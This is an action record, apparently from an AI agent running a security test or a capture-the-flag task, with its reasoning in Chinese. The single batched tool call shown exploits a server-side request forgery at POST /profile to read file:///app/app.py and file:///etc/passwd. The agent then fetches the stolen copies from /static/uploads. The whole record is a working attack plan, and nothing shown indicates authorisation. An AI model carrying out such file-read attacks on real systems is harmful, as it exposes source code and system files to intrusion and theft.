# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 批量尝试/app/app.py和/etc/passwd确认非proc路径可读性

## Params

```json
{"@action":"tool_compose","human_readable_thought":"批量尝试/app/app.py和/etc/passwd确认非proc路径可读性","identifier":"ssrf_batch_paths","tool_compose_payload":"[{\"call_id\":\"fetch_app_path\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST /profile SSRF读取file:///app/app.py，Docker常见工作目录路径\",\"depends_on\":[],\"allow_failure\":true},{\"call_id\":\"fetch_etc_passwd\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST /profile SSRF读取file:///etc/passwd，确认非/proc路径是否可读\",\"depends_on\":[],\"allow_failure\":true},{\"call_id\":\"read_app_path\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /static/uploads/app.py读取保存的源码内容\",\"depends_on\":[\"fetch_app_path\"]},{\"call_id\":\"read_passwd\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /static/uploads/passwd确认/etc/passwd是否被读取保存\",\"depends_on\":[\"fetch_etc_passwd\"]}]"}
```

